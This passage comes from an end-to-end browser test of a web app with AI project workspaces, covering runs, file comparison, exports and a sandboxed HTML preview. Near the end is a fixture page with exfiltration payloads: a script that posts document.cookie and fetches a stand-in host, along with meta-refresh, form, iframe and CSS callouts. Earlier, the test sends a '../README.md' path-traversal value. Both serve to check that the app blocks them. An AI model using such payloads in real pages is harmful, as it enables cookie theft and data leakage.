    assert.deepEqual(imageRequests, [{ prompt: 'A fixture postcard', width: 1024, height: 1024 }]);
    assert.equal(imageGenerations[0].status, 'ready');
    assert.deepEqual([...imageStorage.values()], [imageBytes]);
    await page.reload();
    if (viewport.width < 768) await page.getByRole('button', { name: 'Open conversations' }).click();
    await page.getByRole('button', { name: fusionTitle, exact: true }).click();
    await image.waitFor();
    await image.evaluate((element) => element.decode());

    subscription = null;
    await page.route('**/api/workspaces', route => route.fulfill({ status: 503, json: { error: 'fixture unavailable' } }), { times: 1 });
    await page.goto(appOrigin + '/workspaces');
    await page.getByRole('alert').filter({hasText:'Could not load your workspaces. Please try again.'}).waitFor();
    const retryWorkspace = page.getByRole('button', { name: 'Retry loading workspaces', exact: true });
    await retryWorkspace.click();
    await page.getByText('Available with Pro and Unlimited.', { exact: false }).waitFor();
    assert.equal(await retryWorkspace.count(), 0);
    console.log('Workspace initial-load retry recovered without navigation at ' + viewport.width + 'px.');
    const denied = await page.request.post(appOrigin + '/api/workspaces', {
      data: { title: 'Fixture workspace', goal: workspaceGoal, completion_criteria: workspaceCriteria, web_search_enabled: false },
    });
    assert.equal(denied.status(), 403, await denied.text());
    assert.equal(workspaces.length, 0);

    subscription = { plan: 'pro', status: 'active' };
    await page.reload();
    await page.getByRole('button', { name: 'Set up manually', exact: true }).click();
    await page.getByLabel('Project name').fill('Fixture workspace');
    await page.getByLabel('Goal', { exact: true }).fill(workspaceGoal);
    await page.getByLabel('Completion criteria').fill(workspaceCriteria);
    const requiredFilesField = page.getByRole('textbox', { name: 'Required files', exact: true });
    await requiredFilesField.fill(workspaceRequiredFiles.join('\n'));
    const webPreference = page.getByLabel('Web Search by default in project chat', { exact: true });
    const searchDefault = page.getByLabel('Use Web Search by default for runs', { exact: true });
    const filesDefault = page.getByLabel('Use attached files by default for runs', { exact: true });
    const runSearch = page.getByLabel(/Use saved Web Search for this run/);
    const runFiles = page.getByLabel(/Use attached project files for this run/);
    await webPreference.check();
    await searchDefault.check();
    await filesDefault.check();
    await page.getByRole('button', { name: 'Save workspace' }).click();
    await page.getByText('Workspace saved.', { exact: true }).waitFor();
    assert.equal(workspaces.length, 1);
    await page.reload();
    await page.getByRole('heading', { name: 'Fixture workspace', exact: true }).waitFor();
    const projectSettings = page.getByText('Project settings', { exact: true });
    await verifyWorkspaceDraftGuard(page);
    assert.equal(await webPreference.isChecked(), true);
    assert.equal(await searchDefault.isChecked(), true);
    assert.equal(await filesDefault.isChecked(), true);
    await runFiles.waitFor();
    assert.equal(await runFiles.isDisabled(), true);
    assert.equal(await runFiles.isChecked(), false);
    assert.equal(await requiredFilesField.inputValue(), workspaceRequiredFiles.join('\n'));
    const invalidFiles = await page.request.patch(appOrigin + '/api/workspaces', {
      data: { ...workspaces[0], required_files: ['../README.md'] },
    });
    assert.equal(invalidFiles.status(), 400);
    await page.getByLabel('Project status').selectOption('complete');
    await page.getByRole('button', { name: 'Save workspace' }).click();
    await page.getByText('Workspace saved.', { exact: true }).waitFor();
    assert.equal(workspaces[0].status, 'complete');
    await page.getByRole('link', { name: 'Open project chat' }).click();
    await page.getByRole('heading', { name: 'Fixture workspace', exact: true }).waitFor();
    await page.getByText('Web Search is on. Your current message is sent to an external search provider.', { exact: true }).waitFor();
    await page.getByRole('button', { name: 'Saved files', exact: true }).click();
    const projectFilesPicker = page.getByRole('dialog', { name: 'Saved files', exact: true });
    await projectFilesPicker.getByRole('button', { name: 'fixture.txt', exact: true }).click();
    await projectFilesPicker.getByRole('button', { name: 'Done', exact: true }).click();
    await sendText('Review the fixture project');
    await page.getByText('The fixture project has a review step. [1]', { exact: true }).waitFor();
    assert.equal(searchQueries.at(-1), 'Review the fixture project');
    await page.getByRole('link', { name: 'Fixture News', exact: true }).waitFor();

    await page.goto(appOrigin + '/workspaces');
    await page.getByRole('heading', { name: 'Fixture workspace', exact: true }).waitFor();
    const startRun = page.getByRole('button', { name: 'Start a run', exact: true });
    const teamChoice = page.getByRole('checkbox', { name: 'Have two AIs plan and build together', exact: true });
    await teamChoice.check();
    await page.getByRole('button', { name: 'Build with two AIs', exact: true }).waitFor();
    await teamChoice.uncheck();
    await runSearch.waitFor();
    assert.equal(await runSearch.isChecked(), true);
    assert.equal(await runFiles.isChecked(), true);
    await startRun.click();
    assert.equal((await page.request.get(appOrigin + '/api/workspace-runner')).status(), 401);
    const tick = async () => {
      const response = await page.request.get(appOrigin + '/api/workspace-runner', {
        headers: { Authorization: 'Bearer ' + cronSecret },
      });
      assert.equal(response.status(), 200, await response.text());
      return (await response.json()).processed;
    };
    await page.getByRole('button', { name: 'Pause', exact: true }).click();
    await page.getByText('Paused · 0 of 3 attempts', { exact: true }).waitFor();
    assert.equal(await tick(), false);
    await page.getByRole('button', { name: 'Resume', exact: true }).click();
    await page.getByText('Waiting for the runner · 0 of 3 attempts', { exact: true }).waitFor();

    const mismatchedRun = await page.request.patch(appOrigin + '/api/workspaces/runs', {
      data: { action: 'advance', id: randomUUID() },
    });
    assert.equal(mismatchedRun.status(), 409);
    assert.equal(workspaceRuns[0].attempts, 0);
    const nextStep = page.getByRole('button', { name: 'Run next step', exact: true });
    await nextStep.click();
    await page.getByText('Initial fixture draft', { exact: true }).waitFor();
    await page.getByText('Waiting for the runner · 1 of 3 attempts', { exact: true }).waitFor();
    const requiredChecks = page.getByRole('region', { name: 'Required file checks', exact: true });
    const checklistStatus = requiredChecks.getByRole('listitem').filter({ hasText: 'src/launch-checklist.md' });
    await checklistStatus.getByText('Missing', { exact: true }).waitFor();
    assert.equal(workspaceRuns[0].steps[0].readyForReview, false);

    await page.goto(appOrigin + '/chat');
    assert.equal(await tick(), true);
    assert.equal(await tick(), false, 'The runner cannot claim the step before the retry time.');
    assert.equal(workspaceRuns[0].steps.at(-1).artifact, 'Initial fixture draft');
    assert.ok(Date.parse(workspaceRuns[0].retry_at) - Date.now() > 150_000, 'Honor the provider retry delay.');
    await page.goto(appOrigin + '/workspaces');
    await page.getByText('Waiting to retry · 2 of 3 attempts', { exact: true }).waitFor();
    await page.getByText(/Previous attempt: DeepSeek temporarily rejected the workspace request \(HTTP 429\)/).waitFor();
    const nextAttempt = page.getByText('Next attempt available at', { exact: false }).locator('time');
    assert.equal(await nextAttempt.getAttribute('datetime'), workspaceRuns[0].retry_at);
    assert.equal(await nextStep.isDisabled(), true);
    workspaceRuns[0].retry_at = new Date(Date.now() - 1_000).toISOString();
    assert.equal(await tick(), true);
    await page.reload();
    await page.getByText('Ready for your review · 3 of 3 attempts', { exact: true }).waitFor();
    await page.getByText('Fixture project ready for review', { exact: true }).waitFor();
    await checklistStatus.getByText('Present', { exact: true }).waitFor();
    await page.getByText('Attached sources · fixture.txt', { exact: true }).waitFor();
    await page.getByText('3 of 24 saved files · 21 file slots remaining', { exact: true }).waitFor();
    await page.getByRole('progressbar', { name: 'Saved project bytes used', exact: true }).waitFor();
    const projectFiles = page.getByRole('list', { name: 'Project files', exact: true });
    const preview = page.getByRole('region', { name: 'File preview', exact: true });
    await projectFiles.getByRole('button', { name: 'README.md', exact: true }).click();
    assert.equal(await preview.locator('pre').textContent(), '# Fixture project');
    await projectFiles.getByRole('button', { name: 'src/index.js Updated', exact: true }).click();
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "review";');
    await preview.getByRole('button', { name: 'Show previous version', exact: true }).click();
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "draft";');
    await preview.getByRole('button', { name: 'Show saved version', exact: true }).click();
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "review";');
    // Exercise the actual comparison controls at both configured viewport widths.
    const compare = preview.getByRole('button', { name: 'Compare changes', exact: true });
    await compare.click();
    const comparison = preview.getByRole('region', { name: 'File change comparison', exact: true });
    await comparison.getByText('+1 added · −1 removed lines', { exact: true }).waitFor();
    assert.equal(await comparison.getByText('export const status = "draft";', { exact: true }).count(), 1);
    assert.equal(await comparison.getByText('export const status = "review";', { exact: true }).count(), 1);
    assert.deepEqual(await comparison.locator('[aria-label="Previous line"]').allTextContents(), ['1', '']);
    assert.deepEqual(await comparison.locator('[aria-label="Saved line"]').allTextContents(), ['', '1']);
    assert.equal(await preview.getByRole('button', { name: 'Close comparison', exact: true }).getAttribute('aria-pressed'), 'true');
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > innerWidth), false, 'Comparison should fit the viewport.');
    const compactToggle = comparison.getByRole('checkbox', { name: 'Hide unchanged sections' });
    assert.equal(await compactToggle.isChecked(), false, 'Full comparison is the default.');
    await compactToggle.check();
    assert.equal(await comparison.getByText('export const status = "draft";', { exact: true }).count(), 1);
    assert.equal(await comparison.getByText('export const status = "review";', { exact: true }).count(), 1);
    assert.deepEqual(await comparison.locator('[aria-label="Previous line"]').allTextContents(), ['1', '']);
    assert.deepEqual(await comparison.locator('[aria-label="Saved line"]').allTextContents(), ['', '1']);
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > innerWidth), false, 'Compact comparison should fit the viewport.');
    await compactToggle.uncheck();
    console.log(`Compact comparison toggle and changed-line retention passed at ${viewport.width}px.`);
    await page.screenshot({ path: join(screenshotDir, `file-comparison-${viewport.width}.png`) });
    await preview.getByRole('button', { name: 'Close comparison', exact: true }).click();
    await comparison.waitFor({ state: 'hidden' });
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "review";');
    // Temporarily extend the existing fixture snapshots; no user or provider data.
    const earlierFile = workspaceRuns[0].steps[0].files.find(file => file.path === 'src/index.js');
    const laterFile = workspaceRuns[0].steps.at(-1).files.find(file => file.path === 'src/index.js');
    assert.ok(earlierFile && laterFile);
    const earlierContent = earlierFile.content, laterContent = laterFile.content;
    const longBefore = Array.from({ length: 460 }, (_, i) => 'fixture line ' + (i + 1));
    const longAfter = [...longBefore];
    longAfter[249] = 'fixture change at line 250';
    longAfter[250] = 'fixture line 251 ' + 'long-token-'.repeat(180);
    longAfter[429] = 'fixture change at line 430';
    earlierFile.content = longBefore.join('\n');
    laterFile.content = longAfter.join('\n');
    try {
      await page.reload();
      await projectFiles.getByRole('button', { name: 'src/index.js Updated', exact: true }).click();
      await compare.click();
      await comparison.getByText('+3 added · −3 removed lines', { exact: true }).waitFor();
      await comparison.getByText('Page 1 of 3', { exact: true }).waitFor();
      const changesNav = comparison.getByRole('group', { name: 'Navigate changes' });
      await changesNav.getByText('2 change groups', { exact: true }).waitFor();
      const lineJump = comparison.getByRole('group', { name: 'Go to file line' });
      await lineJump.getByRole('textbox', { name: 'Line number' }).fill('430');
      await lineJump.getByRole('textbox', { name: 'Line number' }).press('Enter');
      await lineJump.getByText('Saved line 430', { exact: true }).waitFor();
      await comparison.getByText('Page 3 of 3', { exact: true }).waitFor();
      await comparison.getByRole('button', { name: 'Previous lines', exact: true }).click();
      await comparison.getByRole('button', { name: 'Previous lines', exact: true }).click();
      await changesNav.getByRole('button', { name: 'Next change', exact: true }).click();
      await changesNav.getByText('Change 1 of 2', { exact: true }).waitFor();
      await comparison.getByText('Page 2 of 3', { exact: true }).waitFor();
      await changesNav.getByRole('button', { name: 'Next change', exact: true }).click();
      await changesNav.getByText('Change 2 of 2', { exact: true }).waitFor();
      await comparison.getByText('Page 3 of 3', { exact: true }).waitFor();
      await changesNav.getByRole('button', { name: 'Previous change', exact: true }).click();
      await changesNav.getByText('Change 1 of 2', { exact: true }).waitFor();
      const jump = comparison.getByRole('combobox', { name: 'Jump to changed page', exact: true });
      assert.deepEqual(await jump.locator('option').allTextContents(), ['Choose a changed page', 'Page 2 (4 changed lines)', 'Page 3 (2 changed lines)']);
      await jump.selectOption('2');
      await comparison.getByText('Page 3 of 3', { exact: true }).waitFor();
      await comparison.getByText('fixture change at line 430', { exact: true }).waitFor();
      assert.equal(await comparison.getByRole('button', { name: 'Next lines', exact: true }).isDisabled(), true);
      await jump.selectOption('1');
      await comparison.getByText('fixture change at line 250', { exact: true }).waitFor();
      const lineViewport = comparison.locator('[aria-label="Compared file lines"]');
      const wrapToggle = comparison.getByRole('checkbox', { name: 'Wrap long lines', exact: true });
      assert.ok(await lineViewport.evaluate(el => el.scrollWidth > el.clientWidth), 'Long line should initially scroll.');
      await wrapToggle.check();
      assert.ok(await lineViewport.evaluate(el => el.scrollWidth <= el.clientWidth + 1), 'Wrapped line must fit the viewport.');
      await wrapToggle.uncheck();
      const find = comparison.getByRole('searchbox', { name: 'Find in comparison' });
      await find.fill('fixture change at line');
      await comparison.getByText('2 matching lines', { exact: true }).waitFor();
      await find.press('Enter');
      await comparison.getByText('Match 1 of 2', { exact: true }).waitFor();
      await comparison.getByText('Page 2 of 3', { exact: true }).waitFor();
      await comparison.getByRole('button', { name: 'Next match', exact: true }).click();
      await comparison.getByText('Match 2 of 2', { exact: true }).waitFor();
      await comparison.getByText('Page 3 of 3', { exact: true }).waitFor();
      await comparison.getByRole('button', { name: 'Previous match', exact: true }).click();
      await comparison.getByText('Match 1 of 2', { exact: true }).waitFor();
      await find.fill('nonexistent fixture query');
      await comparison.getByText('No matching lines', { exact: true }).waitFor();
      assert.equal(await comparison.getByRole('button', { name: 'Next match', exact: true }).isDisabled(), true);
      await find.fill('');
      await compactToggle.check();
      await comparison.getByText('fixture change at line 430', { exact: true }).waitFor();
      assert.equal(await jump.count(), 0);
      assert.ok((await comparison.getByText(/unchanged lines hidden/).count()) > 0);
      assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > innerWidth), false);
      await compactToggle.uncheck();
      await comparison.getByText('Page 1 of 3', { exact: true }).waitFor();
      await page.screenshot({ path: join(screenshotDir, `long-file-comparison-${viewport.width}.png`) });
      console.log(`Long-file comparison pagination, jump navigation and compact retention passed at ${viewport.width}px.`);
    } finally {
      earlierFile.content = earlierContent;
      laterFile.content = laterContent;
      await page.reload();
      await projectFiles.getByRole('button', { name: 'src/index.js Updated', exact: true }).click();
    }
    await compare.click();
    await comparison.waitFor();
    const changeFilter = page.getByRole('combobox', { name: 'Filter by file change', exact: true });
    await changeFilter.selectOption('Removed');
    await comparison.waitFor({ state: 'hidden' });
    assert.equal(await projectFiles.getByRole('button').count(), 1);
    assert.equal(await preview.locator('pre').textContent(), '<strong>Remove this rough note.</strong>');
    await changeFilter.selectOption('all');
    await projectFiles.getByRole('button', { name: 'src/index.js Updated', exact: true }).click();
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "review";');
    console.log(`File comparison, change-filter isolation and viewport fit passed at ${viewport.width}px.`);
    await preview.getByRole('button', { name: 'Copy file', exact: true }).click();
    await preview.getByText('File copied.', { exact: true }).waitFor();
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), 'export const status = "review";');
    const fileDownloadEvent = page.waitForEvent('download');
    await preview.getByRole('button', { name: 'Download file', exact: true }).click();
    const singleFile = await fileDownloadEvent;
    assert.equal(singleFile.suggestedFilename(), 'index.js');
    const singleParts = [];
    for await (const part of await singleFile.createReadStream()) singleParts.push(Buffer.from(part));
    assert.equal(Buffer.concat(singleParts).toString('utf8'), 'export const status = "review";');
    const fileFilter = page.getByRole('searchbox', { name: 'Filter project files', exact: true });
    const scope = page.getByRole('combobox', { name: 'Project file search scope', exact: true });
    await scope.selectOption('saved');
    await fileFilter.fill('export const status');
    await projectFiles.getByRole('button', { name: 'src/index.js Updated', exact: true }).waitFor();
    assert.equal(await projectFiles.getByRole('button').count(), 1);
    await scope.selectOption('previous');
    await fileFilter.fill('Remove this rough note');
    await projectFiles.getByRole('button', { name: 'temporary.txt Removed', exact: true }).waitFor();
    assert.equal(await projectFiles.getByRole('button').count(), 1);
    await page.getByRole('button', { name: 'Clear search', exact: true }).click();
    await scope.selectOption('path');
    await fileFilter.fill('readme');
    await projectFiles.getByRole('button', { name: 'README.md', exact: true }).waitFor();
    assert.equal(await projectFiles.getByRole('button').count(), 1);
    await page.getByText('Export selected saved files', { exact: true }).click();
    await page.getByRole('button', { name: 'Select visible saved files', exact: true }).click();
    await page.getByText(/^1 of [1-9][0-9]* saved files selected$/).waitFor();
    assert.equal(await page.getByRole('checkbox', { name: 'README.md', exact: true }).isChecked(), true);
    const selectedZipPromise = page.waitForEvent('download');
    await page.getByRole('button', { name: 'Download selected ZIP', exact: true }).click();
    const selectedZip = await selectedZipPromise;
    const selectedZipChunks = [];
    for await (const chunk of await selectedZip.createReadStream()) selectedZipChunks.push(chunk);
    const selectedZipFiles = unzipSync(Buffer.concat(selectedZipChunks));
    assert.deepEqual(Object.keys(selectedZipFiles), ['project/README.md']);
    assert.equal(strFromU8(selectedZipFiles['project/README.md']), '# Fixture project');
    await page.getByRole('button', { name: 'Clear export selection', exact: true }).click();
    assert.equal(await page.getByRole('button', { name: 'Download selected ZIP', exact: true }).isDisabled(), true);
    await page.getByText('Export selected saved files', { exact: true }).click();
    await fileFilter.fill('no-matching-file');
    await page.getByText('No files match your search.', { exact: true }).waitFor();
    await page.getByRole('button', { name: 'Clear search', exact: true }).click();
    await projectFiles.getByRole('button', { name: 'src/index.js Updated', exact: true }).waitFor();
    await projectFiles.getByRole('button', { name: 'temporary.txt Removed', exact: true }).focus();
    await page.keyboard.press('Enter');
    assert.equal(await preview.locator('pre').textContent(), '<strong>Remove this rough note.</strong>');
    assert.equal(await preview.locator('strong').count(), 0, 'Generated file text should be displayed literally.');
    const snapshot = page.getByLabel('Saved step', { exact: true });
    await snapshot.selectOption({ label: 'Step 1' });
    await projectFiles.getByRole('button', { name: 'src/index.js Added', exact: true }).click();
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "draft";');
    await snapshot.selectOption({ label: 'Step 2 (latest)' });
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "review";');
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > innerWidth), false, 'File review should fit the viewport.');
    const downloadStepArchive = async (step) => {
      const link = page.getByRole('link', { name: `Download step ${step} ZIP`, exact: true });
      const event = page.waitForEvent('download');
      await link.click();
      const zip = await event;
      assert.equal(zip.suggestedFilename(), `fixture-workspace-step-${step}.zip`);
      const stream = await zip.createReadStream();
      const parts = [];
      for await (const part of stream) parts.push(Buffer.from(part));
      return unzipSync(Buffer.concat(parts));
    };
    const archiveEndpoint = '/api/workspaces/runs/' + workspaceRuns[0].id + '/archive';
    assert.equal((await fetch(appOrigin + archiveEndpoint + '?step=1')).status, 401);
    assert.equal((await page.request.get(appOrigin + archiveEndpoint + '?step=0')).status(), 400);
    assert.equal((await page.request.get(appOrigin + archiveEndpoint + '?step=3')).status(), 404);
    const archive = await downloadStepArchive(2);
    assert.deepEqual(Object.keys(archive).sort(), ['WORKSPACE-REVIEW.md', 'project/README.md', 'project/src/index.js', 'project/src/launch-checklist.md']);
    assert.match(strFromU8(archive['WORKSPACE-REVIEW.md']), /Fixture project ready for review/);
    assert.ok(strFromU8(archive['WORKSPACE-REVIEW.md']).includes('- `src/launch-checklist.md` · present'));
    assert.equal(strFromU8(archive['project/README.md']), '# Fixture project');
    assert.equal(strFromU8(archive['project/src/index.js']), 'export const status = "review";');

    await snapshot.selectOption({ label: 'Step 1' });
    await page.getByText('Initial fixture draft', { exact: true }).waitFor();
    const earlierArchive = await downloadStepArchive(1);
    assert.match(strFromU8(earlierArchive['WORKSPACE-REVIEW.md']), /Initial fixture draft/);
    assert.ok(strFromU8(earlierArchive['WORKSPACE-REVIEW.md']).includes('- `src/launch-checklist.md` · missing'));
    assert.equal(strFromU8(earlierArchive['project/src/index.js']), 'export const status = "draft";');
    assert.equal(strFromU8(earlierArchive['project/temporary.txt']), '<strong>Remove this rough note.</strong>');
    const rejectedBranch = await page.request.post(appOrigin + '/api/workspaces/runs', {
      data: { workspace: workspaceRuns[0].workspace_id, parentRunId: workspaceRuns[0].id, parentStep: 3, useWebSearch: false },
    });
    assert.equal(rejectedBranch.status(), 404);
    assert.equal(workspaceRuns.length, 1);
    assert.deepEqual(projectModelCalls, [
      { model: 'deepseek-flash', step: 1, webSearch: true },
      { model: 'deepseek-flash', step: 2, webSearch: false },
      { model: 'deepseek-flash', step: 2, webSearch: false },
    ]);

    const originalRun = workspaceRuns[0];
    await snapshot.selectOption({ label: 'Step 2 (latest)' });
    const unsavedGoal = page.getByLabel('Goal', { exact: true });
    if (!await unsavedGoal.isVisible()) await projectSettings.click();
    await unsavedGoal.fill('Unsaved review notes');
    await page.getByRole('button', { name: 'Approve step 2', exact: true }).click();
    await page.getByText('Draft approved.', { exact: true }).waitFor();
    assert.equal(await unsavedGoal.inputValue(), 'Unsaved review notes');
    assert.equal(workspaces[0].goal, workspaceGoal);
    const approvedZip = page.getByRole('link', { name: 'Download approved ZIP', exact: true });
    const approvedPath = archiveEndpoint + '?step=2';
    assert.equal(await approvedZip.getAttribute('href'), approvedPath);
    await page.getByText('Approved step', { exact: true }).waitFor();

    subscription = { plan: 'unlimited', status: 'active' };
    await page.reload();
    await page.getByLabel('Feedback for the next run').fill(reviewFeedback);
    assert.equal(await runSearch.isChecked(), true);
    assert.equal(await runFiles.isChecked(), true);
    await runSearch.uncheck();
    await runFiles.uncheck();
    await page.getByRole('button', { name: 'Continue from draft', exact: true }).click();
    await page.getByText('Waiting for the runner · 0 of 5 attempts', { exact: true }).waitFor();
    assert.equal(await tick(), true);
    await page.reload();
    await page.getByText('Ready for your review · 1 of 5 attempts', { exact: true }).waitFor();
    assert.deepEqual(projectModelCalls.at(-1), { model: 'deepseek-v4-pro', step: 1, webSearch: false });
    const revised = workspaceRuns[0];
    assert.equal(revised.parent_run_id, originalRun.id);
    assert.equal(revised.feedback, reviewFeedback);
    assert.deepEqual(revised.steps[0].files, [
      { path: 'README.md', content: '# Fixture project' },
      { path: 'src/index.js', content: 'export const status = "launch checklist";' },
      { path: 'src/launch-checklist.md', content: '# Launch checklist' },
    ]);
    assert.equal(originalRun.steps.at(-1).files[1].content, 'export const status = "review";');
    await page.getByText('Revised fixture draft with launch checklist', { exact: true }).waitFor();
    await projectFiles.getByRole('button', { name: 'src/index.js Updated', exact: true }).click();
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "launch checklist";');
    await preview.getByRole('button', { name: 'Show previous version', exact: true }).click();
    assert.equal(await preview.locator('pre').textContent(), 'export const status = "review";');

    const priorDraft = page.locator('details').filter({ has: page.getByText('Earlier draft · Ready for your review', { exact: true }) });
    await priorDraft.locator(':scope > summary').click();
    await priorDraft.getByLabel('Saved step', { exact: true }).selectOption({ label: 'Step 1' });
    await priorDraft.getByRole('button', { name: 'Use step 1 for next run', exact: true }).click();
    await page.getByText('Starting from step 1 · Made the first project draft.', { exact: true }).waitFor();
    assert.equal(await runSearch.isChecked(), true);
    assert.equal(await runFiles.isChecked(), true);
    await runSearch.uncheck();
    await runFiles.uncheck();
    const workspaceDirectionButtons = priorDraft.getByRole('region', { name: 'Choose a direction', exact: true });
    assert.equal(await workspaceDirectionButtons.getByRole('button').count(), 3);
    await workspaceDirectionButtons.getByRole('button', { name: 'Create Guided launch', exact: true }).click();
    await page.getByText('Saved draft before ending', { exact: true }).waitFor();
    assert.equal(workspaceRuns[0].parent_run_id, originalRun.id);
    assert.equal(workspaceRuns[0].parent_step, 1);
    assert.equal(workspaceRuns[0].feedback, endRunFeedback);
    assert.equal(workspaceRuns[0].attempts, 1, 'Choosing a direction should start the first attempt.');
    await page.getByText('Continued from step 1 of a saved draft', { exact: true }).waitFor();
    assert.deepEqual(workspaceRuns[0].steps[0].files, originalRun.steps[0].files);
    assert.equal(originalRun.steps.at(-1).artifact, 'Fixture project ready for review');
    assert.equal(revised.steps[0].artifact, 'Revised fixture draft with launch checklist');
    let releaseStep;
    endingStepStarted = false;
    endingStepGate = new Promise((resolve) => { releaseStep = resolve; });
    const inFlight = tick();
    try {
      await page.getByText('Working · 2 of 5 attempts', { exact: true }).waitFor();
      for (let attempt = 0; !endingStepStarted && attempt < 30; attempt += 1) await delay(100);
      assert.equal(endingStepStarted, true, 'The provider should still be working when the run is ended.');
      await page.getByRole('button', { name: 'End run', exact: true }).click();
      await page.getByRole('button', { name: 'End this run', exact: true }).click();
      await page.getByText('Ended · 2 of 5 attempts', { exact: true }).waitFor();
    } finally {
      releaseStep();
    }
    assert.equal(await inFlight, false, 'A late step cannot write after its run ends.');
    assert.equal(await tick(), false, 'An ended run should never be claimed again.');
    await page.reload();
    await page.getByText('Ended · 2 of 5 attempts', { exact: true }).waitFor();
    await page.getByText('Saved draft before ending', { exact: true }).waitFor();
    await page.getByRole('button', { name: 'Continue from draft', exact: true }).waitFor();
    assert.deepEqual(workspaceRuns[0].steps.map(({ artifact }) => artifact), ['Saved draft before ending']);
    assert.equal(await approvedZip.getAttribute('href'), approvedPath);
    const approvedDownload = page.waitForEvent('download');
    await approvedZip.click();
    assert.equal((await approvedDownload).suggestedFilename(), 'fixture-workspace-step-2.zip');

    const savedRun = workspaceRuns[0];
    const originalSnapshot = structuredClone(savedRun.steps[0]);
    const editPreview = page.getByRole('region', { name: 'File preview', exact: true });
    await page.getByRole('list', { name: 'Project files', exact: true }).getByRole('button', { name: 'README.md', exact: true }).click();
    await editPreview.getByRole('button', { name: 'Edit file', exact: true }).click();
    await editPreview.getByRole('textbox', { name: 'Edit file contents', exact: true }).fill('# Owner revision');
    await editPreview.getByRole('button', { name: 'Save new version', exact: true }).click();
    await page.getByText('Manual revision · Not AI reviewed', { exact: true }).waitFor();
    assert.equal(savedRun.steps.length, 2);
    assert.deepEqual(savedRun.steps[0], originalSnapshot);
    assert.equal(savedRun.steps[1].manualRevision, true);
    assert.equal(savedRun.attempts, 2);
    await page.reload();
    await page.getByText('Manual revision · Not AI reviewed', { exact: true }).waitFor();
    assert.equal(await editPreview.locator('pre').textContent(), '# Owner revision');
    assert.equal(await approvedZip.getAttribute('href'), approvedPath);

    await page.getByRole('button',{name:'New file',exact:true}).click();
    await page.getByLabel('File path',{exact:true}).fill('notes.txt');
    const initialContents = page.getByRole('textbox',{name:'Initial file contents (optional)',exact:true});
    await initialContents.fill('😀'.repeat(6001));
    assert.equal(await page.getByRole('button',{name:'Create file',exact:true}).isDisabled(),true);
    await initialContents.fill('Saved initial notes 😀');
    await page.getByRole('button',{name:'Create file',exact:true}).click();
    await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'notes.txt Added',exact:true}).waitFor();
    await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'notes.txt Added',exact:true}).click();
    await editPreview.getByRole('button',{name:'Rename file',exact:true}).click();
    await page.getByLabel('File path',{exact:true}).fill('renamed.txt');
    await page.getByRole('button',{name:'Confirm rename',exact:true}).click();
    await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'renamed.txt Added',exact:true}).click();
    await editPreview.getByRole('button',{name:'Delete file',exact:true}).click();
    await page.getByRole('button',{name:'Confirm delete',exact:true}).click();
    await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'renamed.txt Removed',exact:true}).waitFor();
    await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'renamed.txt Removed',exact:true}).click();
    const beforeRestore = structuredClone(savedRun.steps.at(-1));
    await editPreview.getByRole('button',{name:'Restore removed file',exact:true}).click();
    await page.getByRole('button',{name:'Confirm file restore',exact:true}).click();
    await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'renamed.txt Added',exact:true}).waitFor();
    assert.deepEqual(savedRun.steps.at(-2),beforeRestore);
    assert.equal(savedRun.steps.at(-1).files.find(f=>f.path==='renamed.txt').content,'Saved initial notes 😀');
    await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'README.md',exact:true}).click();
    await editPreview.getByRole('button',{name:'Duplicate file',exact:true}).click();
    await page.getByLabel('File path',{exact:true}).fill('README.md');
    await page.getByRole('button',{name:'Confirm duplicate',exact:true}).click();
    await page.getByRole('alert').filter({hasText:'File already exists.'}).waitFor();
    const beforeCopy = structuredClone(savedRun.steps.at(-1));
    await page.getByLabel('File path',{exact:true}).fill('README-copy.md');
    await page.getByRole('button',{name:'Confirm duplicate',exact:true}).click();
    await page.getByRole('list',{name:'Project files',exact:true}).getByRole('button',{name:'README-copy.md Added',exact:true}).waitFor();
    assert.deepEqual(savedRun.steps.at(-2),beforeCopy);
    assert.equal(savedRun.steps.at(-1).files.find(f=>f.path==='README-copy.md').content,'# Owner revision');
    const latestDraft = page.locator('details').filter({ has: page.getByText('Latest draft · Ended', { exact: true }) });
    await latestDraft.getByLabel('Saved step',{exact:true}).selectOption({label:'Step 1'});
    await page.getByRole('button',{name:'Restore step 1',exact:true}).click();
    await page.getByRole('button',{name:'Confirm restore',exact:true}).click();
    await page.getByText('Restored files from step 1',{exact:false}).waitFor();
    assert.deepEqual(savedRun.steps.at(-1).files, originalSnapshot.files);
    assert.equal(savedRun.attempts,2);

    // Only fixture data: exercise the actual sandboxed preview, including
    // malicious markup and CSS, without adding any external dependency.
    savedRun.steps.at(-1).files.push({path:'demo/index.html',content:
      '<link rel="stylesheet" href="theme.css"><meta http-equiv="refresh" content="0;url=https://preview-exfil.invalid/"><h1 class="demo">Preview fixture</h1><details><summary>Open details</summary><p>Native interaction</p></details><form action="https://preview-exfil.invalid/"><label><input type="checkbox" onclick="fetch(\'https://preview-exfil.invalid/\')">Toggle</label><button>Submit</button></form><a href="https://preview-exfil.invalid/">External link</a><img src="https://preview-exfil.invalid/image"><script>parent.postMessage(document.cookie,"*");fetch("https://preview-exfil.invalid/")</script><iframe src="https://preview-exfil.invalid/"></iframe>'},
      {path:'demo/theme.css',content:'.demo{color:rgb(17,34,51);background-image:url(https://preview-exfil.invalid/css)}'});
    let leakedRequests = 0;
    const detectLeak = route => { leakedRequests++; return route.abort(); };
    await page.route('https://preview-exfil.invalid/**', detectLeak);
    await page.reload();
    await page.getByRole('list', {name:'Project files',exact:true}).getByRole('button',{name:'demo/index.html Added',exact:true}).click();
